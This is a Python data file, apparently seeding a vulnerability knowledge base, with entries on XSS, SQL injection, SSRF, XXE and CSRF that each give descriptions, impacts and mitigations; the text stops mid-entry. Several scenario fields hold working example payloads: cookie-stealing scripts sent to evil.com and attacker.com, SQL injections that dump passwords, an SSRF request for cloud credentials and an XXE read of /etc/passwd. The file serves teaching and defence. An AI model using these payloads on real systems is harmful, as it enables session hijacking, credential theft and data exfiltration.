VULNERABILITIES = [

    # -------------------------------------------------------------------------
    # XSS — parent
    # -------------------------------------------------------------------------
    {
        "slug": "xss",
        "title": "Cross-Site Scripting (XSS)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "injection"],
        "description": (
            "Cross-Site Scripting (XSS) is a client-side injection vulnerability where an attacker injects malicious scripts "
            "into web pages viewed by other users. The browser executes the injected script in the context of the vulnerable "
            "site, granting it access to cookies, session tokens, and DOM content. XSS arises when user-supplied input is "
            "rendered in an HTML response without proper encoding or sanitisation. It remains one of the most widespread "
            "vulnerabilities in web applications and consistently appears in the OWASP Top 10."
        ),
        "impact": (
            "Successful exploitation allows an attacker to steal session cookies and hijack authenticated sessions, perform "
            "actions on behalf of the victim, capture keystrokes or form data including passwords, redirect users to "
            "phishing pages, and deliver drive-by malware. In applications with privileged users, XSS can escalate to "
            "full account takeover or administrative compromise."
        ),
        "mitigations": [
            "Apply context-aware output encoding (HTML, JS, CSS, URL) using a trusted library such as OWASP Java Encoder or DOMPurify.",
            "Implement a strict Content Security Policy (CSP) to block inline script execution and restrict script sources.",
            "Validate and reject unexpected characters in user input at the server side before processing.",
            "Set the HttpOnly and Secure flags on session cookies to prevent JavaScript access.",
            "Use modern frameworks (React, Angular, Vue) that escape output by default and avoid dangerouslySetInnerHTML / innerHTML patterns.",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://owasp.org/www-community/attacks/xss/"],
    },

    # XSS subtypes
    {
        "slug": "xss-reflected",
        "title": "Reflected XSS",
        "parent_slug": "xss",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "injection", "reflected"],
        "description": (
            "Reflected XSS occurs when malicious script is embedded in a URL or POST parameter and immediately reflected "
            "back in the HTTP response without persistent storage. The victim must be tricked into clicking a crafted link, "
            "typically delivered via phishing email or a malicious third-party website. The injected payload executes in "
            "the victim's browser within the security context of the vulnerable application. Unlike stored XSS, the attack "
            "is not persisted on the server and only affects users who interact with the attacker-controlled link."
        ),
        "impact": (
            "An attacker can steal the victim's session cookie and hijack the authenticated session, perform CSRF-like "
            "actions on behalf of the user, capture credentials entered on the page, or redirect the user to a phishing "
            "site. The impact is scoped to individual targeted victims but is widely exploitable at scale via mass phishing campaigns."
        ),
        "mitigations": [
            "Encode all user-supplied values before inserting them into HTML context using libraries like OWASP Java Encoder.",
            "Implement a Content Security Policy with 'script-src self' to prevent execution of injected scripts.",
            "Reject or strip unexpected HTML characters (<, >, \", ') at the input validation layer.",
            "Use the X-XSS-Protection header (for legacy browsers) and modern CSP as the primary defence.",
            "Educate users to inspect URLs and avoid clicking unrecognised links from untrusted sources.",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A search endpoint at /search?q=<input> reflects the query value directly into the page: "
            "'You searched for: <input>'. An attacker crafts the URL /search?q=<script>document.location='https://evil.com/steal?c='+document.cookie</script> "
            "and sends it to a victim. On clicking, the victim's session cookie is exfiltrated."
        ),
        "references": ["https://portswigger.net/web-security/cross-site-scripting/reflected"],
    },
    {
        "slug": "xss-stored",
        "title": "Stored XSS",
        "parent_slug": "xss",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "injection", "stored", "persistent"],
        "description": (
            "Stored XSS (also called persistent XSS) occurs when malicious script is saved on the server — in a database, "
            "comment field, profile, message board, or log — and subsequently rendered to other users. Every user who views "
            "the affected page executes the attacker's script automatically without needing to click a crafted link. The "
            "persistence makes this variant significantly more dangerous than reflected XSS, as a single injection can "
            "compromise many users over an extended period."
        ),
        "impact": (
            "An attacker can silently harvest session tokens from all users who view the infected page, perform unauthorised "
            "actions across all affected accounts, spread worm-like payloads to further inject scripts into victim actions, "
            "and achieve persistent access even after the initial injection vector is patched if stolen sessions remain valid."
        ),
        "mitigations": [
            "Sanitise all stored user content using a context-aware HTML sanitisation library (e.g., DOMPurify) before storage or rendering.",
            "Apply output encoding at render time in addition to input sanitisation — defence in depth.",
            "Enforce a strict Content Security Policy to prevent inline script execution.",
            "Use parameterised storage operations to prevent script injection via database fields.",
            "Implement a review/approval workflow for rich user-supplied content in high-risk fields.",
        ],
        "cwe_ids": ["CWE-79", "CWE-116"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A blog application allows users to post comments. An attacker submits a comment containing "
            "<script>fetch('https://attacker.com/log?c='+btoa(document.cookie))</script>. "
            "Every subsequent visitor who reads the blog post silently sends their session cookies to the attacker's server."
        ),
        "references": ["https://portswigger.net/web-security/cross-site-scripting/stored"],
    },
    {
        "slug": "xss-dom",
        "title": "DOM-Based XSS",
        "parent_slug": "xss",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "injection", "dom", "client-side"],
        "description": (
            "DOM-based XSS is a purely client-side vulnerability where the attack payload is processed and executed by the "
            "browser's JavaScript engine without ever being sent to the server. The vulnerability exists in client-side "
            "JavaScript code that reads from attacker-controllable sources (location.hash, location.search, document.referrer, "
            "postMessage) and writes to dangerous sinks (innerHTML, eval, document.write). Because the payload never touches "
            "the server, server-side input validation and WAFs are ineffective against it."
        ),
        "impact": (
            "Impact is equivalent to other XSS variants — session hijacking, credential theft, and malicious redirection. "
            "DOM XSS is particularly difficult to detect via automated scanners and WAFs because the malicious payload "
            "exists only in the URL fragment (#) or is dynamically constructed in JavaScript, making it invisible in server logs."
        ),
        "mitigations": [
            "Audit all client-side JavaScript for dangerous sources (location.*,  document.referrer) writing to dangerous sinks (innerHTML, eval, document.write).",
            "Use textContent instead of innerHTML when inserting dynamic data into the DOM.",
            "Apply DOMPurify to sanitise any HTML before inserting into the DOM.",
            "Implement a strict CSP to limit the impact of any successful injection.",
            "Use a security linter (e.g., eslint-plugin-no-unsanitized) to catch dangerous patterns during development.",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A single-page app reads the URL fragment: let name = decodeURIComponent(location.hash.slice(1)); "
            "document.getElementById('welcome').innerHTML = 'Hello, ' + name; "
            "An attacker shares: https://app.com/home#<img src=x onerror=alert(document.cookie)> — "
            "no server request is made, yet the payload fires in the victim's browser."
        ),
        "references": ["https://portswigger.net/web-security/cross-site-scripting/dom-based"],
    },
    {
        "slug": "xss-blind",
        "title": "Blind XSS",
        "parent_slug": "xss",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "injection", "blind"],
        "description": (
            "Blind XSS is a variant of stored XSS where the payload fires in an application or interface that the attacker "
            "cannot directly observe — typically an internal admin panel, support ticket system, log viewer, or analytics "
            "dashboard. The attacker injects a payload into a user-facing input (feedback form, HTTP header, User-Agent) "
            "that is eventually rendered in a privileged back-end interface. Blind XSS can remain dormant for days or weeks "
            "until an administrator reviews the data."
        ),
        "impact": (
            "Because the payload fires in an administrative or privileged context, blind XSS typically yields higher-impact "
            "results than conventional stored XSS — including admin session hijacking, internal application access, "
            "exfiltration of sensitive operational data, and potentially lateral movement within internal systems accessible "
            "from the admin's browser."
        ),
        "mitigations": [
            "Apply the same output encoding and CSP controls to internal/admin interfaces as to public-facing applications.",
            "Never assume internal tools are safe from XSS — they are often less rigorously tested.",
            "Use out-of-band detection tools (e.g., XSS Hunter) during penetration testing to identify blind XSS sinks.",
            "Sanitise all stored data before rendering in any context, regardless of the intended audience.",
            "Enforce separate session cookies for admin interfaces with short expiry and IP binding.",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A customer support portal captures the User-Agent header and displays it verbatim in an internal ticketing "
            "system. An attacker sends a request with User-Agent: <script src=https://xsshunter.com/payload.js></script>. "
            "When a support agent opens the ticket, the payload fires in their authenticated admin browser session."
        ),
        "references": ["https://xsshunter.trufflesecurity.com/"],
    },
    {
        "slug": "xss-mutation",
        "title": "Mutation XSS (mXSS)",
        "parent_slug": "xss",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web"],
        "tags": ["pentest", "injection", "advanced", "bypass"],
        "description": (
            "Mutation XSS (mXSS) exploits the browser's HTML parsing and serialisation behaviour, where a sanitiser "
            "accepts an apparently safe HTML string, but the browser's DOM mutation during parsing transforms it into "
            "a malicious executable form. The attack bypasses client-side HTML sanitisers by supplying input that looks "
            "harmless as a string but is mutated into executable script once parsed by the browser engine. Different "
            "browsers mutate HTML differently, making mXSS highly browser-specific and difficult to detect with "
            "static analysis."
        ),
        "impact": (
            "mXSS bypasses sanitisers that are trusted as the primary defence, effectively rendering the sanitisation "
            "layer useless. An attacker who can trigger mXSS achieves the same impact as stored or reflected XSS — "
            "session hijacking, data theft, and UI redressing — while bypassing the security controls that defenders "
            "believe are protecting them."
        ),
        "mitigations": [
            "Use DOMPurify version 2.4+ which includes mXSS-specific fixes and force-closes HTML mutations.",
            "Sanitise HTML after it has been parsed by the DOM (serialize → sanitise → re-parse) rather than on the raw string.",
            "Keep sanitiser libraries up to date as new mXSS vectors are continuously discovered.",
            "Prefer allowlist-based sanitisers that only permit known-safe tags and attributes.",
            "Apply CSP as a secondary defence layer to limit exploitability of bypass scenarios.",
        ],
        "cwe_ids": ["CWE-79"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://cure53.de/fp170.pdf"],
    },

    # -------------------------------------------------------------------------
    # SQL Injection — parent + subtypes
    # -------------------------------------------------------------------------
    {
        "slug": "sqli",
        "title": "SQL Injection",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "injection", "database"],
        "description": (
            "SQL Injection occurs when untrusted user input is incorporated into a database query without proper "
            "parameterisation, allowing an attacker to alter the query's logic. The attacker can append or modify SQL "
            "clauses to bypass authentication, extract arbitrary data, modify or delete records, and in some configurations "
            "execute operating system commands. SQL injection has been the most consistently critical web vulnerability "
            "for over two decades and still affects a significant proportion of web applications."
        ),
        "impact": (
            "Exploitation can lead to full database exfiltration including credentials, PII, and financial data, "
            "authentication bypass granting administrative access without valid credentials, data manipulation or "
            "destruction, and in some databases (MSSQL with xp_cmdshell, MySQL with FILE privilege) remote code execution "
            "on the underlying server."
        ),
        "mitigations": [
            "Use parameterised queries (prepared statements) for all database interactions — never concatenate user input into SQL.",
            "Apply an ORM (Hibernate, SQLAlchemy, ActiveRecord) that abstracts raw query construction.",
            "Enforce least-privilege database accounts — the application user should only have SELECT/INSERT/UPDATE on required tables.",
            "Implement a WAF as an additional layer, but not as the sole defence.",
            "Conduct regular automated scanning with tools such as SQLMap and manual code review of all query construction points.",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://owasp.org/www-community/attacks/SQL_Injection"],
    },
    {
        "slug": "sqli-union",
        "title": "UNION-Based SQL Injection",
        "parent_slug": "sqli",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "database"],
        "description": (
            "UNION-based SQL injection leverages the SQL UNION operator to append an additional SELECT statement to the "
            "original query, allowing the attacker to retrieve data from other tables in the database. The technique "
            "requires the attacker to determine the number of columns in the original query and find columns with "
            "compatible data types. Results are returned directly in the application's HTTP response, making it the "
            "fastest and most direct method of data extraction when applicable."
        ),
        "impact": (
            "Direct exfiltration of any data accessible to the database user — including credentials, PII, credit card "
            "numbers, and internal configuration — within a single request. An attacker can enumerate entire database "
            "schemas and extract all table contents in a systematic, automated fashion using tools like SQLMap."
        ),
        "mitigations": [
            "Parameterise all database queries — UNION injection is only possible through unsanitised string concatenation.",
            "Limit database user privileges to only the tables and operations the application requires.",
            "Suppress detailed database error messages in production to avoid leaking schema information.",
            "Use a WAF rule set that detects UNION SELECT patterns as an additional layer.",
            "Perform regular code review and DAST scanning focused on all query construction paths.",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A product search endpoint builds: SELECT name, price FROM products WHERE category='<input>'. "
            "An attacker submits: ' UNION SELECT username, password FROM users-- "
            "The response now includes all usernames and hashed passwords from the users table."
        ),
        "references": ["https://portswigger.net/web-security/sql-injection/union-attacks"],
    },
    {
        "slug": "sqli-blind-boolean",
        "title": "Blind Boolean-Based SQL Injection",
        "parent_slug": "sqli",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "database", "blind"],
        "description": (
            "Boolean-based blind SQL injection is used when the application does not return query results in its response "
            "but exhibits different behaviour depending on whether a condition evaluates to TRUE or FALSE. The attacker "
            "crafts queries that ask the database yes/no questions (e.g., is the first character of the admin password 'a'?) "
            "and infers data one bit at a time by observing changes in the application's response. While slower than "
            "UNION-based techniques, it is effective against applications that only reveal existence or absence of results."
        ),
        "impact": (
            "Despite the slow extraction speed, boolean-based blind SQLi can exfiltrate complete database contents including "
            "credentials and sensitive records. Automation tools like SQLMap make extraction of thousands of records feasible "
            "within hours. The technique is broadly applicable and works against most database engines."
        ),
        "mitigations": [
            "Use parameterised queries — the root cause is identical to all SQL injection variants.",
            "Normalise application responses to return uniform output regardless of query results, preventing boolean inference.",
            "Rate-limit database-backed endpoints to slow automated blind injection tools.",
            "Monitor for anomalous query patterns and high request rates to the same endpoint.",
            "Apply WAF rules that detect common boolean injection patterns (AND 1=1, AND 1=2, etc.).",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A login form returns 'Welcome back' for valid users and 'Invalid credentials' for invalid ones. "
            "The attacker submits: admin' AND SUBSTRING(password,1,1)='a'-- "
            "By iterating over all characters, they reconstruct the admin password without any direct data output."
        ),
        "references": ["https://portswigger.net/web-security/sql-injection/blind"],
    },
    {
        "slug": "sqli-blind-time",
        "title": "Time-Based Blind SQL Injection",
        "parent_slug": "sqli",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "database", "blind", "time-based"],
        "description": (
            "Time-based blind SQL injection injects database sleep functions (SLEEP(), WAITFOR DELAY, pg_sleep()) to "
            "infer information from the database based on the HTTP response time rather than response content. If the "
            "application takes longer than usual to respond, the injected condition is true. This technique is used "
            "when the application provides completely uniform responses regardless of query results, making boolean-based "
            "inference impossible. It is the most reliable blind injection technique but also the slowest."
        ),
        "impact": (
            "Full database exfiltration is achievable through time-based inference, albeit slowly. Additionally, the "
            "injection of sleep commands can be used as a denial-of-service vector, causing the application to hang "
            "and exhaust database connection pools under automated attack."
        ),
        "mitigations": [
            "Parameterise all queries — this is the only reliable fix for all SQL injection variants.",
            "Set strict query execution timeouts on the database to limit the impact of injected sleep calls.",
            "Monitor for unusually slow database queries and correlated HTTP response time anomalies.",
            "Apply connection pool limits to prevent sleep-based DoS from exhausting database resources.",
            "Use a WAF that detects SLEEP, WAITFOR, and pg_sleep injection patterns.",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A product ID parameter is injected with: 1; IF (SELECT COUNT(*) FROM users WHERE username='admin')>0 WAITFOR DELAY '0:0:5'-- "
            "If the response takes 5+ seconds, the admin account exists. The attacker iterates to extract the full password character by character."
        ),
        "references": ["https://portswigger.net/web-security/sql-injection/blind#exploiting-blind-sql-injection-by-triggering-time-delays"],
    },
    {
        "slug": "sqli-error-based",
        "title": "Error-Based SQL Injection",
        "parent_slug": "sqli",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "database"],
        "description": (
            "Error-based SQL injection forces the database to generate error messages that contain the results of "
            "injected expressions. By crafting inputs that cause type conversion errors or division-by-zero conditions, "
            "the attacker can coerce the database to embed query results (such as table names, column values, or "
            "version strings) within the error message text, which is then returned in the HTTP response. This technique "
            "is database-specific and relies on verbose error disclosure."
        ),
        "impact": (
            "Error-based injection enables rapid, direct exfiltration of database contents when verbose errors are enabled. "
            "It exposes database schema structure, version information, and data values, dramatically accelerating "
            "the reconnaissance and exfiltration phases of an attack compared to blind techniques."
        ),
        "mitigations": [
            "Disable verbose database error messages in production — return generic error pages instead.",
            "Parameterise all database queries to prevent injection entirely.",
            "Configure a custom error handler that logs detailed errors server-side without exposing them to the client.",
            "Use a WAF to detect and block common error-based injection payloads (EXTRACTVALUE, UPDATEXML, etc.).",
            "Regularly review application error handling to ensure no stack traces or SQL errors leak to users.",
        ],
        "cwe_ids": ["CWE-89", "CWE-209"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "MySQL query: SELECT * FROM users WHERE id='1' — injecting 1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))-- "
            "causes MySQL to throw an XPath error embedding the first user's password in the error message returned in the HTTP response."
        ),
        "references": ["https://portswigger.net/web-security/sql-injection"],
    },
    {
        "slug": "sqli-second-order",
        "title": "Second-Order SQL Injection",
        "parent_slug": "sqli",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "injection", "database", "advanced"],
        "description": (
            "Second-order SQL injection (also called stored SQL injection) occurs when malicious input is safely stored "
            "in the database during initial submission but is later retrieved and used unsafely in a subsequent database "
            "query. The injection is dormant at insertion time and only activates when the stored value is used as input "
            "to another query. This is particularly dangerous because standard input validation at insertion time may "
            "appear to prevent injection, while the actual vulnerable usage occurs elsewhere in the codebase."
        ),
        "impact": (
            "Second-order SQLi is often missed by automated scanners that only test input at the point of submission. "
            "It can persist undetected for extended periods and fires when triggered by normal application workflows, "
            "enabling data exfiltration, authentication bypass, or privilege escalation with no immediate visible indication."
        ),
        "mitigations": [
            "Parameterise ALL database queries including those that read from the database — not just those that accept direct user input.",
            "Treat all data retrieved from the database as untrusted when using it in subsequent queries.",
            "Conduct thorough code review tracing all data flows from storage to reuse in query construction.",
            "Implement data flow analysis tooling (SAST) that tracks taint propagation across storage and retrieval boundaries.",
            "Apply the principle that parameterisation must be universal — no exceptions for 'internal' data.",
        ],
        "cwe_ids": ["CWE-89"],
        "owasp_refs": ["OWASP A03:2021 - Injection"],
        "cve_ids": [],
        "scenario": (
            "A user registers with the username: admin'-- which is stored safely (escaped). "
            "Later, the password-change function retrieves the username from the DB and builds: "
            "UPDATE users SET password='new' WHERE username='admin'-- ' — the comment truncates the WHERE clause, "
            "resetting the admin password instead of the current user's."
        ),
        "references": ["https://owasp.org/www-community/attacks/SQL_Injection"],
    },

    # -------------------------------------------------------------------------
    # SSRF
    # -------------------------------------------------------------------------
    {
        "slug": "ssrf",
        "title": "Server-Side Request Forgery (SSRF)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api", "cloud"],
        "tags": ["owasp", "pentest", "bugbounty", "ssrf", "cloud"],
        "description": (
            "Server-Side Request Forgery (SSRF) is a vulnerability that allows an attacker to induce the server-side "
            "application to make HTTP requests to an arbitrary destination. The attacker controls the URL or part of it "
            "that the server fetches, enabling requests to internal services, cloud metadata endpoints, and localhost "
            "resources that would otherwise be inaccessible. SSRF has become especially critical in cloud environments "
            "where instance metadata services expose IAM credentials."
        ),
        "impact": (
            "SSRF enables an attacker to bypass network controls and access internal services behind firewalls, retrieve "
            "cloud provider IAM credentials from metadata endpoints (AWS IMDS, GCP metadata), perform port scanning of "
            "internal networks, access admin interfaces, and in some cases achieve remote code execution through interaction "
            "with vulnerable internal services."
        ),
        "mitigations": [
            "Validate and restrict allowed URL schemes (allow only https://) and destinations using an allowlist of permitted domains.",
            "Block requests to private IP ranges (10.x, 172.16.x, 192.168.x, 127.x, 169.254.169.254) at the network level.",
            "Use IMDSv2 (token-based metadata) on AWS EC2 instances to prevent unauthenticated metadata retrieval via SSRF.",
            "Disable or firewall metadata endpoint access from application subnets where cloud credentials are not needed.",
            "Avoid forwarding raw user-supplied URLs — resolve hostnames server-side and compare against an allowlist before making requests.",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["OWASP A10:2021 - Server-Side Request Forgery"],
        "cve_ids": ["CVE-2021-22986"],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/ssrf"],
    },
    {
        "slug": "ssrf-cloud-metadata",
        "title": "SSRF — Cloud Metadata Instance Credential Theft",
        "parent_slug": "ssrf",
        "category_slug": "web",
        "severity": "Critical",
        "platform_tags": ["web", "api", "cloud"],
        "tags": ["pentest", "bugbounty", "ssrf", "cloud", "aws", "imds"],
        "description": (
            "This SSRF variant specifically targets cloud provider instance metadata services (AWS IMDSv1 at 169.254.169.254, "
            "GCP at metadata.google.internal, Azure at 169.254.169.254). When the application can be induced to request "
            "these endpoints, the attacker retrieves temporary IAM credentials (Access Key ID, Secret Access Key, Session Token) "
            "attached to the instance's IAM role. These credentials provide API-level access to all AWS services the "
            "role is permitted to access."
        ),
        "impact": (
            "Successful exploitation yields AWS/GCP/Azure credentials that can be used from outside the cloud environment. "
            "Depending on the instance role, this can lead to S3 bucket exfiltration, EC2 instance management, RDS access, "
            "secrets manager exfiltration, and in worst-case scenarios full cloud account compromise. This attack vector "
            "was used in several high-profile breaches including the Capital One data breach (CVE-2019-related)."
        ),
        "mitigations": [
            "Enforce IMDSv2 on all EC2 instances — it requires a session token and prevents SSRF-based metadata access.",
            "Attach minimal IAM roles to instances — follow least-privilege so stolen credentials have limited blast radius.",
            "Block outbound requests to 169.254.169.254 from application processes using iptables/security groups.",
            "Use VPC endpoint policies to restrict which services an instance role can access.",
            "Monitor CloudTrail for API calls using instance credentials from unexpected source IPs.",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["OWASP A10:2021 - Server-Side Request Forgery"],
        "cve_ids": [],
        "scenario": (
            "A web app accepts a URL parameter for fetching remote images: /fetch?url=https://example.com/img.jpg. "
            "An attacker submits: /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2Role "
            "and receives the instance's AWS Access Key ID, Secret Access Key, and session token in the response body."
        ),
        "references": ["https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html"],
    },
    {
        "slug": "ssrf-blind",
        "title": "Blind SSRF",
        "parent_slug": "ssrf",
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "ssrf", "blind", "oob"],
        "description": (
            "Blind SSRF occurs when the server makes a request to an attacker-controlled or internal URL but does not "
            "return the response body to the attacker. The attacker cannot directly read responses but can use "
            "out-of-band techniques — such as DNS callbacks and HTTP interactions via Burp Collaborator or interactsh — "
            "to confirm that the server issued the request. Blind SSRF is useful for internal network port scanning, "
            "service fingerprinting, and chaining with other vulnerabilities."
        ),
        "impact": (
            "While limited compared to full SSRF, blind SSRF enables network topology mapping of internal infrastructure, "
            "triggering of internal webhooks or unauthenticated APIs, and proof-of-concept demonstrations that escalate "
            "to full read SSRF when response-leaking parameters are discovered. It also confirms exploitability for "
            "chaining with SSRF-to-RCE via vulnerable internal services."
        ),
        "mitigations": [
            "Apply URL validation and allowlisting for all server-side HTTP requests.",
            "Block egress to RFC 1918 addresses and cloud metadata ranges at the network firewall.",
            "Monitor outbound DNS queries and HTTP requests from application servers for anomalous destinations.",
            "Use a DNS firewall to alert on queries to known SSRF testing services (burpcollaborator.net, interact.sh).",
            "Implement egress filtering to allow only explicitly required external destinations.",
        ],
        "cwe_ids": ["CWE-918"],
        "owasp_refs": ["OWASP A10:2021 - Server-Side Request Forgery"],
        "cve_ids": [],
        "scenario": (
            "A webhook configuration form accepts a callback URL. The server POSTs to this URL on events. "
            "An attacker enters https://xyz.oastify.com and sees an HTTP interaction — confirming blind SSRF. "
            "They then iterate through 10.0.0.x:8080 to map internal services that respond."
        ),
        "references": ["https://portswigger.net/web-security/ssrf/blind"],
    },

    # -------------------------------------------------------------------------
    # XXE
    # -------------------------------------------------------------------------
    {
        "slug": "xxe",
        "title": "XML External Entity Injection (XXE)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "xml", "injection"],
        "description": (
            "XML External Entity (XXE) injection occurs when an XML parser processes user-controlled input that includes "
            "a reference to an external entity. If the parser is configured to resolve external entities, an attacker "
            "can define entities that reference local files, internal network resources, or trigger out-of-band "
            "interactions. XXE vulnerabilities exist wherever an application parses XML input — file uploads, API "
            "requests, SAML assertions, SVG files, and Office document processing are common attack surfaces."
        ),
        "impact": (
            "XXE enables reading arbitrary local files (including /etc/passwd, application config, private keys), "
            "server-side request forgery against internal services, denial of service via recursive entity expansion "
            "(Billion Laughs attack), and in some configurations remote code execution through XSLT or XXE-to-RFI chains."
        ),
        "mitigations": [
            "Disable external entity processing in the XML parser configuration (set FEATURE_EXTERNAL_GENERAL_ENTITIES to false).",
            "Use a safe XML library or enable secure processing mode (e.g., XMLConstants.FEATURE_SECURE_PROCESSING in Java).",
            "Prefer JSON over XML for APIs where XML processing is not strictly required.",
            "Apply input validation to reject DOCTYPE declarations in user-supplied XML.",
            "Run XML parsers with minimal OS privileges to limit file system access if XXE is triggered.",
        ],
        "cwe_ids": ["CWE-611"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": ["CVE-2021-44228"],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/xxe"],
    },
    {
        "slug": "xxe-file-read",
        "title": "XXE — Local File Read",
        "parent_slug": "xxe",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["owasp", "pentest", "bugbounty", "xml", "file-read"],
        "description": (
            "This XXE variant exploits external entity resolution to read arbitrary files from the server's filesystem. "
            "The attacker defines an external entity referencing a local file path using the file:// URI scheme within "
            "a DOCTYPE declaration. The XML parser resolves the entity and includes the file's contents in the XML "
            "document, which is then returned in the application's response. This is the most commonly encountered "
            "form of XXE in penetration testing."
        ),
        "impact": (
            "Attackers can read sensitive server-side files including /etc/passwd, /etc/shadow, SSH private keys, "
            "application configuration files containing database credentials and API keys, and source code files. "
            "File read via XXE is frequently chained with further attacks once credentials or secrets are obtained."
        ),
        "mitigations": [
            "Disable external entity and DTD processing in XML parser configuration.",
            "Validate that uploaded files match their declared content type — reject XML in unexpected contexts.",
            "Apply file system permissions so the application process cannot read sensitive files outside its working directory.",
            "Use a WAF rule to detect DOCTYPE and ENTITY declarations in incoming XML bodies.",
            "Migrate XML-based APIs to JSON where feasible.",
        ],
        "cwe_ids": ["CWE-611"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": (
            "An application accepts an XML product order. An attacker submits: "
            "<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><order><item>&xxe;</item></order> "
            "The response contains the contents of /etc/passwd."
        ),
        "references": ["https://portswigger.net/web-security/xxe"],
    },
    {
        "slug": "xxe-blind-oob",
        "title": "XXE — Blind Out-of-Band (OOB)",
        "parent_slug": "xxe",
        "category_slug": "web",
        "severity": "High",
        "platform_tags": ["web", "api"],
        "tags": ["pentest", "bugbounty", "xml", "blind", "oob"],
        "description": (
            "Blind OOB XXE is used when the application does not reflect entity values in its response. The attacker "
            "defines an external entity pointing to an attacker-controlled server, triggering an out-of-band HTTP or "
            "DNS interaction that confirms XXE exploitability. Data exfiltration is performed by encoding file contents "
            "in the URL path of the OOB request (e.g., via a parameter entity that concatenates file contents into a URL). "
            "This technique bypasses response-based detection and works against APIs that return minimal output."
        ),
        "impact": (
            "Even when no data appears in HTTP responses, blind OOB XXE can exfiltrate file contents via DNS exfiltration "
            "or HTTP callbacks, confirm exploitability for internal network scanning, and trigger interactions with "
            "internal HTTP services accessible to the application server."
        ),
        "mitigations": [
            "Disable external DTD and entity resolution — this prevents both in-band and OOB XXE.",
            "Monitor egress DNS queries from application servers for anomalous external domain lookups.",
            "Implement network-level egress filtering to prevent application servers from making arbitrary outbound connections.",
            "Use Burp Collaborator or interactsh during security testing to detect blind XXE interactions.",
            "Review all XML parsers in the codebase — libraries and transitive dependencies — for external entity configuration.",
        ],
        "cwe_ids": ["CWE-611"],
        "owasp_refs": ["OWASP A05:2021 - Security Misconfiguration"],
        "cve_ids": [],
        "scenario": None,
        "references": ["https://portswigger.net/web-security/xxe/blind"],
    },

    # -------------------------------------------------------------------------
    # CSRF
    # -------------------------------------------------------------------------
    {
        "slug": "csrf",
        "title": "Cross-Site Request Forgery (CSRF)",
        "parent_slug": None,
        "category_slug": "web",
        "severity": "Medium",
        "platform_tags": ["web"],
        "tags": ["owasp", "pentest", "bugbounty", "csrf"],
        "description": (
            "Cross-Site Request Forgery (CSRF) tricks an authenticated user's browser into making unintended state-changing "
            "requests to a web application where the user is authenticated. Because browsers automatically include cookies "
            "with cross-origin requests, the application cannot distinguish between a legitimate user action and an attacker-"
            "forged request without an additional verification mechanism. CSRF is effective against any action the user is "
            "authorised to perform — password changes, fund transfers, email changes, and privilege escalation."
        ),
        "impact": (
            "An attacker can perform any action on behalf of the authenticated victim — changing passwords or email addresses "
